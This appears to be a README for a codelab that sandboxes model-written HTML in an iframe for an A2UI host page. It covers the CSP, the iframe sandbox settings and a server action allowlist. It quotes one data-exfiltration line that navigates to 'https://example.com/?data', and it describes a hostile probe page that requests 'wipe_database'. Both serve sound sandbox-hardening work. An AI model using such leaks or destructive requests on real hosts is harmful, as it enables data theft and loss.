# A2UI · Open-ended mode

**Goal.** Add one custom component, `HtmlArtifact`, to a custom A2UI catalog. Its payload is model-written HTML. It renders only inside the shared sandbox.

```mermaid
flowchart LR
  M[Model: html] --> S[Server: wrap in createSurface + HtmlArtifact]
  S --> V{schema: custom catalog}
  V --> P[Host page]
  P --> F[iframe sandbox=allow-scripts + CSP first]
  F -->|postMessage genux:event| P
  P -->|A2UI action| G{server allowlist}
```

## Four questions

| Question | Answer |
|---|---|
| Representation | A custom catalog id plus one component schema (`HTML_ARTIFACT_SCHEMA`). With the plain Basic Catalog the same message fails validation. |
| Delivery | Same as the other modes. |
| Rendering | `shared/sandbox/sandbox.py`: `sandbox="allow-scripts"` without `allow-same-origin`, CSP meta injected first, one message shape. |
| Authorization | Frame messages become A2UI actions. The server allowlist is `{"order"}`; `wipe_database` is rejected. |

## Run it

```bash
python demo.py            # offline; writes ../../runs/01_a2ui/open_ended/
python -m pytest -q       # 8 offline tests (3 need the browser)
```

Saved output: a click in the frame becomes `{"name": "order", ... "context": {"cups": 5}}` and the server answers `Order for 5 cups recorded.` A deliberately hostile page reports `parent.document: blocked`, `localStorage: blocked`, `network: blocked`, then asks for `wipe_database`, which the server rejects. Screenshots: `screenshot.png`, `screenshot_probe.png`.

## Read the code in this order

1. `../common/a2ui.py`: `HTML_ARTIFACT_SCHEMA` and how `validate(allow_custom=True)` uses it.
2. `../../shared/sandbox/sandbox.py`: `inject_csp`, `sandbox_iframe`, `validate_event`, `LIMITATIONS`.
3. `app.py`: `CALCULATOR_HTML`, `PROBE_HTML`, `ask_model`, `server_on_action`.
4. `test_codelab.py`: the probe test runs in a real Chromium.

## Blocking navigation takes the host page

The iframe cannot stop itself from navigating: `location = 'https://example.com/?data'` would carry data out even though the frame's policy says no network. The **host page** blocks that with `frame-src 'none'` (`HOST_PAGE_CSP` in `shared/sandbox/sandbox.py`), written into the rendered page as a `<meta>` tag. Embed the frame in a page without that policy and the leak is open.

## What the sandbox does not protect against

CPU and memory abuse, visual deception inside the frame, clickjacking in its box, anything the host does with a valid message, browser bugs and side channels, and wrong or misleading content. The full list prints at the end of `demo.py`.

## Limits

The HTML comes from a script, not a live model. Two layers check events: the page checks the message shape and source frame, the server checks the action name. Neither checks that the user really meant the click.
